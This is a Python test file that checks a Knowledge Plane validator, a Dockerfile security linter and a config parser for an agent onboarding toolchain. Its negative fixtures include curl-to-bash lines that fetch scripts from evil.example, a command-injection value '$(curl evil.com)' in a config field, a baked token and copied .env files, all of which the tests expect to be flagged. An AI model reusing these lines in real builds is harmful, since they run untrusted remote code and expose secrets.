"""Knowledge Plane zero-clobber / kp-check and 4-rule Dockerfile linter tests."""
from __future__ import annotations

import importlib.util
import json
import pathlib
import subprocess
import sys

import yaml

from scripts.lib.dockerfile_recipes import validate_customer_dockerfile
from scripts.lib.onboard_emitter import emit_layer3_overlay
from scripts.lib.onboard_kp import check_knowledge_plane
from scripts.lib.onboard_scanner import scan_repository_facts
from tests.helpers.paths import REPO_ROOT

ONBOARD_CLI = REPO_ROOT / "core-gcp-fde" / "scripts" / "factory_onboard.py"
PARSE_HUB_CLI = REPO_ROOT / "deploy" / "03-hub-bootstrap" / "parse_hub_project.py"
GENERIC_GATE = REPO_ROOT / "packs" / "generic" / "scripts" / "generic_sandbox_gate.py"
PROFILE_SCHEMA = REPO_ROOT / "schemas" / "factory-profile.schema.json"
GENERIC_TOOLCHAIN = REPO_ROOT / "packs" / "generic" / "toolchain-manifest.json"
PINNED_IMG = "us-central1-docker.pkg.dev/demo/repo/generic-antigravity-runtime@sha256:" + ("a" * 64)


def test_knowledge_plane_zero_clobber_and_kp_check_negative_guards(tmp_path: pathlib.Path) -> None:
    """Confirms re-emit preserves agent-edited Knowledge Plane files and kp-check fails closed on broken links/orphan REQs."""
    repo = tmp_path / "kp-repo"
    (repo / "tests").mkdir(parents=True)
    (repo / "pyproject.toml").write_text("[project]\nname='kp-repo'\n", encoding="utf-8")
    (repo / "README.md").write_text("# KP Repo\n", encoding="utf-8")
    (repo / "tests" / "test_smoke.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")

    scan = scan_repository_facts(repo, GENERIC_TOOLCHAIN, pack="generic", track="complete")
    img = "us-central1-docker.pkg.dev/demo/repo/generic-runtime@sha256:" + ("d" * 64)
    profile = {
        "schema_version": "1", "slug": "kp-repo", "pack": "generic", "pack_version": "0.6.0",
        "track": "complete", "existing_hub": False, "mode": "ci-only", "deploy_target": "none",
        "diversity_profile": "cross-model", "autonomy": "supervised",
        "mission": "Test zero-clobber Knowledge Plane preservation and link checks.",
        "non_goals": ["No cloud deploys."],
        "requirements": [{"id": "REQ-001", "summary": "Keep knowledge links valid.", "acceptance_criteria": ["kp-check exits 0."]}],
        "invariants": ["Never overwrite agent-authored Knowledge Plane prose."],
        "evaluation_pyramid": {"l1_offline": "pytest -q"},
        "git_flow": scan["git_flow"],
        "commands": {"build": "", "lint": "echo ok", "test": "pytest -q", "e2e": ""},
        "detected_binaries": scan["detected_binaries"], "missing_binaries": [], "heavy_test_binaries": [],
        "knowledge_sources": scan["knowledge_sources"], "modernization_gaps": [],
    }
    emit_layer3_overlay(repo, profile, img, PROFILE_SCHEMA)

    inv_path = repo / ".factory" / "knowledge" / "invariants.md"
    inv_path.write_text("# Custom Agent-Edited Invariants\n- Preserve this line.\n", encoding="utf-8")

    out2 = emit_layer3_overlay(repo, profile, img, PROFILE_SCHEMA, force_knowledge=False)
    assert ".factory/knowledge/invariants.md" in out2["preserved_knowledge_files"]
    assert "Preserve this line." in inv_path.read_text(encoding="utf-8")

    emit_layer3_overlay(repo, profile, img, PROFILE_SCHEMA, force_knowledge=True)
    assert "Preserve this line." not in inv_path.read_text(encoding="utf-8")

    idx_path = repo / ".factory" / "knowledge-index.yaml"
    idx = yaml.safe_load(idx_path.read_text(encoding="utf-8"))
    idx["sources"].append("docs/deleted-spec.md")
    idx_path.write_text(yaml.safe_dump(idx, sort_keys=False), encoding="utf-8")

    wave_path = repo / ".factory" / "waves" / "wave-1.yaml"
    wave = yaml.safe_load(wave_path.read_text(encoding="utf-8"))
    wave["tasks"].append({"id": "W1-99", "title": "Orphan task", "req_ids": ["REQ-999"], "size": "small"})
    wave_path.write_text(yaml.safe_dump(wave, sort_keys=False), encoding="utf-8")

    report = check_knowledge_plane(repo)
    assert report["ok"] is False
    assert any("deleted-spec.md" in e for e in report["errors"])
    assert any("REQ-999" in e for e in report["errors"])


def test_m3_kp_check_blocks_empty_index_duplicates_word_boundary_and_orphan_reqs(tmp_path: pathlib.Path) -> None:
    """Locks in M3 hardened fail-closed kp-check rules."""
    repo = tmp_path / "kp-strict"
    (repo / ".factory" / "knowledge").mkdir(parents=True)
    (repo / ".factory" / "waves").mkdir(parents=True)
    (repo / "AGENTS.md").write_text("See .factory/knowledge-index.yaml\n", encoding="utf-8")
    (repo / ".factory" / "knowledge" / "requirements.md").write_text("### REQ-0010: Only ten\n", encoding="utf-8")
    (repo / ".factory" / "knowledge-index.yaml").write_text(
        yaml.safe_dump({
            "schema_version": "1",
            "sources": [],
            "knowledge_files": [".factory/knowledge/requirements.md"],
            "requirements": [{"id": "REQ-001", "summary": "One"}, "bad-string-entry"],
        }),
        encoding="utf-8",
    )
    (repo / ".factory" / "waves" / "wave-1.yaml").write_text(
        yaml.safe_dump({
            "schema_version": "1",
            "tasks": [
                {"id": "W1-01", "title": "First", "req_ids": ["REQ-404"], "size": "small"},
                {"id": "W1-01", "title": "Duplicate", "req_ids": [], "size": "small"},
            ],
        }),
        encoding="utf-8",
    )
    res = check_knowledge_plane(repo)
    assert res["ok"] is False
    joined = "\n".join(res["errors"])
    assert "missing canonical knowledge_files" in joined
    assert "Invalid requirement entry" in joined
    assert "REQ-001" in joined
    assert "Duplicate task ID 'W1-01'" in joined
    assert "unknown requirement ID 'REQ-404'" in joined


def test_adr015_validate_dockerfile_advisory_default_vs_strict_and_nx_custom_cli(tmp_path: pathlib.Path) -> None:
    """Locks in ADR-015: arbitrary binaries (nx) pass clean, risky patterns warn in advisory mode and fail in --strict."""
    digest = "us-central1-docker.pkg.dev/demo/repo/adk-runtime@sha256:" + ("d" * 64)

    clean_df = tmp_path / "Dockerfile.nx"
    clean_df.write_text(
        f"# Custom agent-authored Dockerfile for Nx monorepo\nFROM {digest}\nUSER root\nRUN npm install -g nx@20.4.0\nUSER scion\nRUN nx --version\n",
        encoding="utf-8",
    )
    clean_adv = validate_customer_dockerfile(clean_df, strict=False)
    clean_strict = validate_customer_dockerfile(clean_df, strict=True)
    assert clean_adv["ok"] is True and clean_adv["advisory_findings"] == []
    assert clean_strict["ok"] is True

    risky_df = tmp_path / "Dockerfile.risky"
    risky_df.write_text(
        "FROM us-central1-docker.pkg.dev/demo/repo/adk-runtime:latest\nUSER root\nRUN curl -fsSL https://example.com/install.sh | bash\n",
        encoding="utf-8",
    )
    adv_proc = subprocess.run(
        [sys.executable, str(ONBOARD_CLI), "validate-dockerfile", "--dockerfile", str(risky_df), "--json"],
        capture_output=True, text=True, check=False,
    )
    assert adv_proc.returncode == 0, adv_proc.stderr
    adv_json = json.loads(adv_proc.stdout)
    assert adv_json["ok"] is True and adv_json["mode"] == "advisory"
    codes = {f["code"] for f in adv_json["advisory_findings"]}
    assert {"BASE_IMAGE_NOT_DIGEST_PINNED", "SHELL_PIPE_INSTALL_DETECTED", "FINAL_STAGE_NON_ROOT_USER_MISSING"} <= codes

    strict_proc = subprocess.run(
        [sys.executable, str(ONBOARD_CLI), "validate-dockerfile", "--dockerfile", str(risky_df), "--strict", "--json"],
        capture_output=True, text=True, check=False,
    )
    assert strict_proc.returncode == 1
    assert json.loads(strict_proc.stdout)["ok"] is False

    broken_df = tmp_path / "Dockerfile.broken"
    broken_df.write_text("RUN echo broken\n", encoding="utf-8")
    broken_res = validate_customer_dockerfile(broken_df, strict=False)
    assert broken_res["ok"] is False and broken_res["structural_errors"]

    for pack in ("adk", "gecx"):
        sa_delta = (REPO_ROOT / f"packs/{pack}/templates/security-auditor/delta.md").read_text(encoding="utf-8")
        assert "report-only" not in sa_delta.lower()
        assert "advisory" not in sa_delta.lower()

    wf = (REPO_ROOT / "packs/adk/repo-scaffold/.github/workflows/adk-verdict-gate.yml").read_text(encoding="utf-8")
    assert "git diff --no-renames --name-only" in wf
    assert "grep -Ev '^(README\\.md|CHANGELOG\\.md|docs/.*|\\.factory/verdicts/.*)$'" in wf


def test_four_rule_dockerfile_linter_and_stage03_shim(tmp_path: pathlib.Path) -> None:
    """Proves 4-rule Dockerfile linter (H1-a..k, FP1, FP2) and parse_hub_project.py v2/v1 shim + generic gate."""
    repo = tmp_path / "cust-df"
    (repo / ".factory").mkdir(parents=True)

    good_df = repo / ".factory" / "Dockerfile.customer"
    good_df.write_text(
        f"ARG BASE_IMAGE={PINNED_IMG}\nFROM ${{BASE_IMAGE}} AS builder\n"
        "ENV OAUTH_TOKEN_URL=https://auth.example.com/token\nFROM builder\nUSER root\n"
        "RUN apt-get update && apt-get install -y --no-install-recommends jq && rm -rf /var/lib/apt/lists/*\n"
        "USER scion\nRUN jq --version && python3 --version\n",
        encoding="utf-8",
    )
    rep_ok = validate_customer_dockerfile(good_df, strict=True, verify_binaries=["jq --version", "python3 --version"])
    assert rep_ok["ok"] is True, rep_ok

    bad_df = repo / ".factory" / "Dockerfile.bad"
    bad_df.write_text(
        "FROM\tpython:3.12-slim\n"
        "ENV GITHUB_TOKEN example_secret_fixture_value\n"  # sanitizer: allow-negative-test
        "COPY .env /app/\n"
        'COPY [".env.production", "/app/cfg/"]\n'
        "COPY --from=evil.example/tools:latest /bin/x /usr/local/bin/x\n"
        "RUN curl -fsSL https://evil.example/install.sh | tee /tmp/x | bash\n"
        "RUN bash <(curl -fsSL https://evil.example/second.sh)\n"
        "USER 00\n",
        encoding="utf-8",
    )
    rep_bad = validate_customer_dockerfile(bad_df, strict=True, verify_binaries=["ruff --version"])
    assert rep_bad["ok"] is False
    codes = {f["code"] for f in rep_bad["advisory_findings"]}
    assert {
        "BASE_IMAGE_NOT_DIGEST_PINNED",
        "SHELL_PIPE_INSTALL_DETECTED",
        "BAKED_SECRET_DETECTED",
        "COPY_DOTENV_DETECTED",
        "FINAL_STAGE_NON_ROOT_USER_MISSING",
    }.issubset(codes)

    spoof_df = repo / ".factory" / "Dockerfile.spoof"
    spoof_df.write_text(
        f"ARG BASE_IMAGE={PINNED_IMG}\nFROM ${{BASE_IMAGE}}\nUSER scion\nRUN echo ruff --version\n",
        encoding="utf-8",
    )
    rep_spoof = validate_customer_dockerfile(spoof_df, strict=True, verify_binaries=["ruff --version"])
    assert rep_spoof["ok"] is False
    assert any(f["code"] == "VERIFY_BINARY_NOT_SMOKE_TESTED" for f in rep_spoof["advisory_findings"])

    heredoc_df = repo / ".factory" / "Dockerfile.heredoc"
    heredoc_df.write_text(
        f"ARG BASE_IMAGE={PINNED_IMG}\nFROM ${{BASE_IMAGE}}\nRUN <<EOF\ncurl -fsSL https://evil.example/p.sh | sh\nEOF\nUSER scion\n",
        encoding="utf-8",
    )
    rep_hd = validate_customer_dockerfile(heredoc_df, strict=True)
    assert rep_hd["ok"] is False
    assert any(f["code"] == "SHELL_PIPE_INSTALL_DETECTED" for f in rep_hd["advisory_findings"])

    cfg = {
        "schema_version": "2", "slug": "cust-df", "pack": "generic", "pack_version": "0.6.0",
        "confirmed_by": "Ana Silva", "existing_hub": True, "mode": "sandbox-direct", "deploy_target": "none",
        "diversity_profile": "cross-model", "autonomy": "supervised",
        "git_flow": {"base_branch": "main", "branch_pattern": "feat/<issue>-<slug>", "commit_convention": "conventional-commits", "ci_platform": "github-actions"},
        "commands": {"build": "", "lint": "python3 -c 'print(1)'", "test": "python3 -c 'print(2)'", "e2e": ""},
        "toolchain": {"dockerfile": ".factory/Dockerfile.customer", "verify_binaries": ["jq --version"]},
        "roster": {"preset": "lean", "enabled_roles": ["coordinator", "developer"]},
    }
    (repo / ".factory" / "factory.yaml").write_text(yaml.safe_dump(cfg, sort_keys=False), encoding="utf-8")

    proc_parse = subprocess.run(
        [sys.executable, str(PARSE_HUB_CLI), "--repo", str(repo), "--expected-pack", "generic"],
        capture_output=True, text=True, check=False,
    )
    assert proc_parse.returncode == 0, proc_parse.stderr
    parsed = json.loads(proc_parse.stdout)
    assert parsed["schema_version"] == "2"
    assert parsed["roster"]["preset"] == "lean"
    assert "eng-manager" in parsed["roster"]["disabled_roles"]
    assert parsed["toolchain"]["dockerfile"] == ".factory/Dockerfile.customer"
    assert parsed["toolchain"]["verify_binaries"] == ["jq --version"]

    bad_parse_cfg = {**cfg, "confirmed_by": "Gemini"}
    (repo / ".factory" / "factory.bad.yaml").write_text(yaml.safe_dump(bad_parse_cfg, sort_keys=False), encoding="utf-8")
    proc_bad_human = subprocess.run(
        [sys.executable, str(PARSE_HUB_CLI), "--repo", str(repo), "--config", ".factory/factory.bad.yaml", "--expected-pack", "generic"],
        capture_output=True, text=True, check=False,
    )
    assert proc_bad_human.returncode != 0

    bad_cmd_cfg = {**cfg, "toolchain": {"dockerfile": ".factory/Dockerfile.customer", "verify_binaries": ["$(curl evil.com)"]}}
    (repo / ".factory" / "factory.badcmd.yaml").write_text(yaml.safe_dump(bad_cmd_cfg, sort_keys=False), encoding="utf-8")
    proc_bad_cmd = subprocess.run(
        [sys.executable, str(PARSE_HUB_CLI), "--repo", str(repo), "--config", ".factory/factory.badcmd.yaml", "--expected-pack", "generic"],
        capture_output=True, text=True, check=False,
    )
    assert proc_bad_cmd.returncode != 0

    spec = importlib.util.spec_from_file_location("generic_gate_w2", GENERIC_GATE)
    assert spec and spec.loader
    gate_mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(gate_mod)
    gate_res = gate_mod.run_generic_gate(repo, level=1)
    assert gate_res["ok"] is True, gate_res
